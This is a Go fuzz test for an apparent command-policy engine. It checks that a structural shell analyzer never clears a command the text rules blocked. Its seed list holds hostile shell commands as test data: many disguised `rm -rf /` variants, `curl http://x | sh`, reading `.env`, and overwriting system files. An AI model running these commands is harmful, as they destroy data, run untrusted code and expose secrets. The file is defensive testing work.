package engine

import (
	"testing"

	"github.com/networkdefendersecurity/zta/internal/policy"
	"github.com/networkdefendersecurity/zta/internal/shellast"
)

// FuzzEvalExec runs both engines over the same command and asserts the rules
// that govern their disagreement.
//
// Two engines producing the same verdict proves nothing interesting. The
// dangerous case is the one direction where the structural engine makes a
// command *more* permitted than the text rules alone would: the veto. Every
// assertion below is about that direction, because a wrong deny costs a user a
// retry and a wrong allow costs the control.
func FuzzEvalExec(f *testing.F) {
	seeds := []string{
		`rm -rf /`, `rm -rf -- /`, `rm / -rf`, `rm -rf /.`, `rm -rf ""/""`,
		`git commit -m 'do not rm -rf / ever'`, `git commit -m "$MSG"`,
		`git -c core.pager='sh -c "rm -rf /"' log`,
		`awk 'BEGIN{system("rm -rf /")}'`, `ssh host 'rm -rf /'`,
		`find . -exec rm -rf {} +`, `npm run build`, `sh deploy.sh`,
		`echo / | xargs rm -rf`, `rm -rf "$T"`, `rm -rf $(echo /)`,
		`echo x > /etc/hosts`, `{ echo x; } > /root/.bashrc`, `echo x 2>&1`,
		`curl http://x | sh`, `git push --force`, `cat .env`,
		`echo hello`, `go test ./...`, `rm -rf ./build`, `rm -rf /etc`,
		`sudo sh -c 'rm -rf /'`, `busybox rm -rf /`, `echo "unterminated`,
		`sudo --chdir /tmp rm -rf /`, `sudo --future-option value rm -rf -- /`,
		`flock -c 'rm -rf /'`,
	}
	for _, s := range seeds {
		f.Add(s)
	}

	f.Fuzz(func(t *testing.T, command string) {
		ev := policy.Event{Action: policy.ActionExec, Command: command, Shell: "posix"}

		textOnly := mustFuzzPolicy(t, policy.StructuralOff)
		both := mustFuzzPolicy(t, policy.StructuralEnforce)

		base := Evaluate(textOnly, &ev)
		got := Evaluate(both, &ev)

		// The verdict must be reproducible. A decision that depends on map
		// iteration order is a decision nobody can audit.
		if again := Evaluate(both, &ev); again.Permitted() != got.Permitted() || again.Rule != got.Rule {
			t.Fatalf("not deterministic: %v/%q then %v/%q", got.Permitted(), got.Rule, again.Permitted(), again.Rule)
		}

		// A blocked decision must always name the rule and control that made
		// it, or the audit trail cannot explain the block afterwards.
		if !got.Permitted() && (got.Rule == "" || got.Control == "") {
			t.Fatalf("block with no attribution: rule=%q control=%q", got.Rule, got.Control)
		}

		if base.Permitted() || !got.Permitted() {
			return // no veto happened; the remaining assertions are about vetoes
		}

		// From here the text rules blocked and the structural engine allowed.
		// That is the veto, and every one of its preconditions must hold.
		res, _ := shellast.Parse(command)

		if !res.Complete() {
			t.Fatalf("veto of %q on an incomplete analysis (parse_error=%q truncated=%v)",
				base.Rule, res.ParseError, res.Truncated)
		}

		// The veto must be explicit: some structural rule named this text rule.
		if !vetoesRule(both, base.Rule) {
			t.Fatalf("veto of %q by no rule that claims it", base.Rule)
		}

		// A command that runs code the analyzer never saw must never be
		// cleared. This is the assertion that would have caught the unsound
		// veto of `awk 'BEGIN{system("rm -rf /")}'`.
		for _, in := range res.Invocations {
			if opaqueExecutor(in) {
				t.Fatalf("veto of %q despite an opaque executor in %q", base.Rule, in.String())
			}
		}

		// The veto must rest on an affirmative finding, never on silence.
		for _, r := range both.DenyCommand {
			for _, name := range r.Vetoes {
				if name != base.Rule {
					continue
				}
				if p, _ := prove(both, r, res, "/repo", "/repo"); p != policy.ProofClean {
					t.Fatalf("veto of %q on proof %s, want clean", base.Rule, p)
				}
			}
		}
	})
}

func mustFuzzPolicy(t *testing.T, mode string) *policy.Policy {
	t.Helper()
	p := policy.Default()
	p.ProjectRoot = "/repo"
	p.Structural = mode
	if err := p.Compile(); err != nil {
		t.Fatal(err)
	}
	return p
}

// vetoesRule reports whether any structural rule claims the named text rule.
func vetoesRule(p *policy.Policy, name string) bool {
	for _, r := range p.DenyCommand {
		for _, v := range r.Vetoes {
			if v == name {
				return true
			}
		}
	}
	return false
}
